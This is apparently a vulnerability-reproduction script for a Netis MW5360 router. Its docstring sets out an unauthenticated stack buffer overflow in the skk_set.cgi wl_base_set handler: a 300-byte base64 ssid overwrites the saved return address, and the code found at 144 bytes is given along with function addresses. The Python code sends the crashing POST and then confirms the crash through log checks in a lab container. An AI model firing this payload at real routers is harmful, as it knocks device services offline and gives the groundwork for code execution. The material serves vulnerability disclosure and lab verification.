#!/usr/bin/env python3
"""VULN-mw5360-09 — Netis Systems MW5360 V1.0.1.7563 stack buffer overflow in
rep_check() via Base64decode of the `ssid` form value on the wl_base_set
entry of skk_set.cgi (CWE-121).

skk_set.cgi -> skk_set (0x419790) -> loop_set (0x4193b4) iterates the
CGI_SET_FUNC_MAP (0x43b2a0, 20-byte entries {name, w1, w2, w3, w4}).  Entry 15
(0x43b3cc) is:

    name = "wl_base_set"   w1 = rep_check (0x4188f0)
    w2 = 0x4183a4   w3 = NULL

When the form carries a `wl_base_set` parameter, loop_set calls
w1(params, "wl_base_set") = rep_check(params, ...).

rep_check (0x4188f0) has a 0xd8-byte stack frame (saved $ra at $fp+0xd4,
saved $fp at $fp+0xd0) and a 0x80-byte buffer at $fp+0x44 (memset(...,0,0x80)
at 0x418938):

    get_form_value(params, "wl_idx")        0x418918  (must be non-NULL)
    ...
    get_form_value(params, "ssid")          0x418db8  (string 0x427ebc)
    Base64decode($fp+0x44, ssid)            0x418dd0  <-- unbounded
    add_syslog(6, 2, 2, "ssid":"%s",...)    0x418e04

`Base64decode` (libapmib.so, 0x193fc) writes the whole decoded string plus a
trailing NUL into the destination without any length check.  $fp+0x44 is a
0x80-byte buffer; the saved $ra sits 0x90 = 144 bytes above its start
($fp+0xd4 - $fp+0x44).  A `ssid` value of 400 base64 chars decodes to 300
bytes, overwriting the saved $fp and the saved $ra (0x42424242).  rep_check
returns via `lw $ra, 0xd4($sp); jr $ra` (0x418e18 / 0x418e28) -> SIGSEGV,
caught by the binary's segv_handler, which appends

    ./skk_set.cgi(segv_handler+0x40)[0x4071d0]

to /var/log/boa.log.  The CGI dies before it can print ["SUCCESS"], so the
trigger response is HTTP 200 with an EMPTY body, the crash leaves
/tmp/lock_all.lock behind (next skk_set.cgi request returns ["LOCK"]), and boa
itself stays alive.

A minimal triggering form is: wl_base_set=1 & wl_idx=0 & ssid=<base64>.
(No channel / wlanBand / wlanEnabled is needed: with them missing rep_check
takes the `beqz -> 0x418c3c` path and still falls through to 0x418da4 ->
get_form_value("ssid") -> Base64decode.)

Checks in this PoC (all must hold for PASS):
  1. baseline: /var/log/boa.log has no segv_handler line;
  2. unauthenticated context: skk_get.cgi routerState reports login_flag=0
     (no Cookie was ever sent);
  3. control: wl_base_set=1 & wl_idx=0 & ssid=base64("abcdef") -> ["SUCCESS"]
     and adds no segv_handler entry to boa.log;
  4. trigger: ssid=base64(300 bytes of 'B') does NOT return ["SUCCESS"]
     (HTTP 200 + empty body);
  5. trigger: boa.log gains a "./skk_set.cgi(segv_handler+0x40)[0x4071d0]" line;
  6. post-crash state: the next skk_set.cgi request returns ["LOCK"];
  7. boa itself is still alive (GET /login.html -> 200).

Observation of /var/log/boa.log uses `docker exec` on the lab container found
through the published port (lab-only helper).

Usage:
    python3 poc/vuln-mw5360-09-stkof-wlbase-ssid.py --target http://127.0.0.1:56280
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-09-stkof-wlbase-ssid.py --target 127.0.0.1 --port 56280
"""
import argparse
import base64
import json
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SEGV_MARK = "skk_set.cgi(segv_handler"
OVE_N = 300


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=10):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, f"<request failed: {e}>"


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, f"docker ps failed: {e}"
    for line in r.stdout.splitlines():
        if f":{port}->" in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=15)
        return r.returncode, ((r.stdout or b"") + (r.stderr or b"")).decode("utf-8", "replace")
    except Exception as e:
        return 1, f"docker exec failed: {e}"


def boa_log(container):
    _, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return out


def wl_base_post(base, ssid_b64, timeout=10):
    params = {"wl_base_set": "1", "wl_idx": "0"}
    if ssid_b64 is not None:
        params["ssid"] = ssid_b64
    data = urllib.parse.urlencode(params).encode()
    return http_request(f"{base}{SKKSET}", method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=data, timeout=timeout)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print(f"REPRO_VERDICT: {verdict} {evidence}")
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = f"http://{host}:{port}"
    print(f"target={base} nonce={nonce() or '-'}")

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print(f"[FAIL] find container for port {port}: {why}")
            finish("UNVERIFIED", f"cannot locate lab container publishing port {port}: {why}")
    print(f"container={container}")

    checks = Checks()

    # --- 1. baseline ---------------------------------------------------------
    log0 = boa_log(container)
    n0 = log0.count("segv_handler")
    checks.add("baseline: boa.log has no segv_handler line", n0 == 0, f"segv_count={n0}")

    # --- 2. unauth context ---------------------------------------------------
    st, body = http_request(f"{base}{STATE_QUERY}")
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie sent)",
               st == 200 and lf == "0", f"HTTP {st} login_flag={lf}")

    # --- 3. control: short ssid -> SUCCESS, no crash -------------------------
    ctl = base64.b64encode(b"abcdef").decode()
    st, body = wl_base_post(base, ctl)
    checks.add("control: wl_base_set=1 & wl_idx=0 & ssid=base64('abcdef') -> [\"SUCCESS\"]",
               st == 200 and '"SUCCESS"' in body, f"HTTP {st} body={body[:80]!r}")
    log1 = boa_log(container)
    n1 = log1.count("segv_handler")
    checks.add("control: short ssid adds no segv_handler to boa.log", n1 == n0,
               f"segv_count {n0}->{n1}")

    # --- 4. trigger: ssid = base64(300 bytes) overflows the 0x80 buffer -----
    big = base64.b64encode(b"B" * OVE_N).decode()
    st, body = wl_base_post(base, big)
    checks.add("trigger: ssid=base64(300 bytes) does not return [\"SUCCESS\"] (CGI dies mid-request)",
               not (st == 200 and '"SUCCESS"' in body), f"HTTP {st} body={body[:80]!r}")

    # --- 5. trigger evidence ------------------------------------------------
    log2 = boa_log(container)
    n2 = log2.count("segv_handler")
    tail = " | ".join([l for l in log2.splitlines() if l.strip()][-2:])
    checks.add("trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV)",
               n2 > n1 and SEGV_MARK in log2, f"segv_count {n1}->{n2} tail={tail[:200]}")

    # --- 6. post-crash state: lock file left behind -------------------------
    st, body = wl_base_post(base, None)
    checks.add("post-crash: next skk_set.cgi request returns [\"LOCK\"]",
               st == 200 and '"LOCK"' in body, f"HTTP {st} body={body[:80]!r}")

    # --- 7. boa is still alive ----------------------------------------------
    st, _ = http_request(f"{base}/login.html")
    checks.add("boa still serving /login.html (only the CGI dies)", st == 200, f"HTTP {st}")

    if args.json:
        print(json.dumps({"checks": checks.items, "container": container},
                         ensure_ascii=False, indent=2))

    ev = ("unauthenticated POST /cgi-bin/skk_set.cgi wl_base_set=1&wl_idx=0&ssid=<400 b64 chars> "
          "crashed netis.cgi in rep_check (Base64decode into 0x80 stack buffer at fp+0x44, $ra "
          "144 bytes above): HTTP 200 empty body, boa.log gained "
          "'./skk_set.cgi(segv_handler+0x40)[0x4071d0]', next request -> [\"LOCK\"]; control "
          f"ssid=base64('abcdef') -> [\"SUCCESS\"] and no segv; login_flag={lf}")
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", f"PoC 异常: {type(e).__name__}: {e}")
